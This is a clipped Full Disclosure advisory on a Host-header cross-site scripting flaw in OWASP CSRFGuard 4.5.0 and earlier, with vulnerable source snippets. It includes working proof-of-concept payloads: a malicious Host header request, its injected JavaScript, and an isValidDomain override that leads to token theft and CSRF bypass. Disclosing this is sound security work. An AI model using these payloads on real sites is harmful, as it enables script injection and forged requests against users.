---
title: OWASP CSRFGuard <=4.5.0 Cross-Site Scripting (XSS) via Host Header Reflection
source: https://seclists.org/fulldisclosure/2026/Dec/51
source_host: seclists.org
clip_date: 2026-12-22T15:30:37+08:00
trace_id: 5a25809d-c592-47af-a78a-58f5f9cd0743
content_hash: e18081ed0ad94f7e429c497f941422c965bf38a28ff18d9870a40be96b4590a2
status: synced
tags: []
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43e75244-d011-8198-b785-dc8def335691
ioc: null
---

## Full Disclosure mailing list archives

## OWASP CSRFGuard <=4.5.0 Cross-Site Scripting (XSS) via Host Header Reflection

* * *

*From*: Daniel Owens via Fulldisclosure <fulldisclosure () seclists org>  
*Date*: Thu, 17 Dec 2026 21:13:19 +0000  

* * *

````swift
CSRFGuard versions 4.5.0 and below (as well as the current snapshot) allow cross-site scripting (XSS) via malicious 
`Host` headers that are then reflected into JavaScript sent to the client.

Impact
For all installations that leverage a more permissive servlet container (e.g., WildFly 26.1.3 and Payara Server 
5.2022.5), the attackers can successfully inject arbitrary client-side scripts.  For servlet containers such as Apache 
Tomcat or Eclipse Jetty, this defect is latent.

In cached environments, Host header poisoning provides a direct pathway to stored, widespread exploitation. Even 
without caching, attackers can reach this sink via reverse proxies that honour `X-Forwarded-Host`, HTTP request 
smuggling, or applications deployed behind wildcard DNS entries, as well as a variety of other attacks and mechanisms.

This vulnerability can be leveraged to directly read the nonce and issue arbitrary forged requests across the victim 
site on behalf of the current user, serving as yet another mechanism through which the OWASP CSRFGuard's purported 
cross-site request forgery (CSRF) protections can be trivially bypassed (in addition to the others disclosed by us 
today), as well as be used in a variety of other attacks (e.g., attacking the client, attacking the server, as well as 
chained and proxied attacks).

Examples
The Code
The information system's `JavaScriptServlet` builds its bootstrap JavaScript by chaining `String.replace` calls against 
the shipped `csrfguard.js` template; for the `%DOMAIN_ORIGIN%` placeholder it substitutes the operator-configured 
`org.owasp.csrfguard.domainOrigin` when set and otherwise falls through to `parseDomain(request.getRequestURL())`, 
which returns `java.net.URL.getHost()` on the servlet-container-reconstructed request Uniform Resource Locator (URL) 
without any validation, sanitisation, or escaping.  The configuration default for `domainOrigin` is `null` -- neither 
the shipped `csrfguard.properties` nor any bundled test application overrides it -- and the resulting string is spliced 
directly into a single-quoted JavaScript string literal that forms the second argument to 
`isValidDomain(document.domain, '...')` in the generated script.

`JavaScriptServlet.writeJavaScript` chains `String.replace` invocations against the template to build the bootstrap 
script.  For `%DOMAIN_ORIGIN%`, it falls back to `parseDomain(request.getRequestURL())` whenever `getDomainOrigin()` 
returns `null` and `parseDomain` delegates to `new URL(url.toString()).getHost()` without validating, sanitising, or 
escaping/encoding the user-supplied data.  The `MalformedURLException` branch substitutes the full unencoded request 
Uniform Resource Locator (URL) into the same placeholder, broadening the sink rather than failing closed.

The bootstrap template places the `%DOMAIN_ORIGIN%` placeholder inside a single-quoted JavaScript string literal that 
forms the second argument to `isValidDomain(document.domain, '...')`.  An apostrophe in the substituted value closes 
the containing literal and the following `Host` bytes are parsed as JavaScript.  As the expression executes inside of 
the `if` condition before `masterTokenValue` is assigned on line 594, injected code can override `isValidDomain (e.g., 
x'+(isValidDomain=function(){return true})-')` such that the body executes normally or simply issue a same-origin fetch 
to `JavaScriptServlet` to read the victim's master token and perform arbitrary CSRF therefrom.

```java
    public static final Pair<String, String> DOMAIN_ORIGIN = Pair.of("org.owasp.csrfguard.domainOrigin", null);
```
Code snippet from `org.owasp.csrfguard.config.properties.ConfigParameters`, 
`csrfguard/src/main/java/org/owasp/csrfguard/config/properties/ConfigParameters.java`, line 53, showing the null 
default for `domainOrigin`

```java
                this.domainOrigin = PropertyUtils.getProperty(properties, ConfigParameters.DOMAIN_ORIGIN);
```
Code snippet from `org.owasp.csrfguard.config.PropertiesConfigurationProvider`, 
`csrfguard/src/main/java/org/owasp/csrfguard/config/PropertiesConfigurationProvider.java`, line 163, showing the unset 
default loaded into the provider

```java
                   .replace(UNPROTECTED_EXTENSIONS_IDENTIFIER, 
String.valueOf(csrfGuard.getJavascriptUnprotectedExtensions()))
                   .replace(DOMAIN_ORIGIN_IDENTIFIER, ObjectUtils.defaultIfNull(csrfGuard.getDomainOrigin(), 
StringUtils.defaultString(parseDomain(request.getRequestURL()))))
                   .replace(DOMAIN_STRICT_IDENTIFIER, Boolean.toString(csrfGuard.isJavascriptDomainStrict()))
```
Code snippet from `org.owasp.csrfguard.servlet.JavaScriptServlet`, 
`csrfguard/src/main/java/org/owasp/csrfguard/servlet/JavaScriptServlet.java`, lines 201-203, showing the 
request-derived host spliced into the template without encoding

```java
    private static String parseDomain(final StringBuffer url) {
        try {
            return new URL(url.toString()).getHost();
        } catch (final MalformedURLException e) {
            // Should not occur. javax.servlet.http.HttpServletRequest.getRequestURL should only returns valid URLs.
            return "INVALID_URL: " + url.toString();
        }
    }
```
Code snippet from the same file, lines 218-225, showing the host returned verbatim from `java.net.URL.getHost()` 
without a host-name grammar check

```javascript
        if (isValidDomain(document.domain, '%DOMAIN_ORIGIN%')) {
            var tokenName = '%TOKEN_NAME%';
            var masterTokenValue = '%TOKEN_VALUE%';
            console.debug('Master token [' + tokenName + ']: ', masterTokenValue);
```
Code snippet from `csrfguard/src/main/resources/csrfguard.js`, lines 592-595, showing the `%DOMAIN_ORIGIN%` placeholder 
inside a single-quoted JavaScript string literal and the master token in the adjacent scope

Dynamic Exploit on Red Hat WildFly 26.1.3 (Undertow)
The following request-response pair demonstrates the attack on a stock WildFly 26.1.3 deployment bound to loopback port 
8080, with the unmodified `csrfguard-test-jsp` application and no `domainOrigin` override in the webapp's properties.

```http
GET /JavaScriptServlet HTTP/1.1
Host: x'-alert(document.domain)-'y.example:8080
User-Agent: curl/8.21.0
Accept: */*
```
An attacker issues the bootstrap request with a single malformed header, no session cookie, and no Referer

```http
HTTP/1.1 200 OK
Expires: 0
Connection: keep-alive
Cache-Control: no-cache, no-store
Set-Cookie: JSESSIONID=Xsce6vMQ6HsU9pAsQcKMeN5IO_TZb98lHKU1Glcz.ip-10-76-1-90; path=/
Pragma: no-cache
Transfer-Encoding: chunked
Content-Type: text/javascript;charset=ISO-8859-1
```
WildFly returns an HTTP 200 bootstrap response and a brand-new session cookie

```javascript
if (isValidDomain(document.domain, 'x'-alert(document.domain)-'y.example')) {
```
The exact line emitted at `csrfguard.js` template position 592 in the response body; the opening literal closes at the 
first apostrophe, `-alert(document.domain)-` evaluates as a binary subtraction whose side effect executes 
`alert(document.domain)`, and `'y.example'` closes the trailing string
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/

````
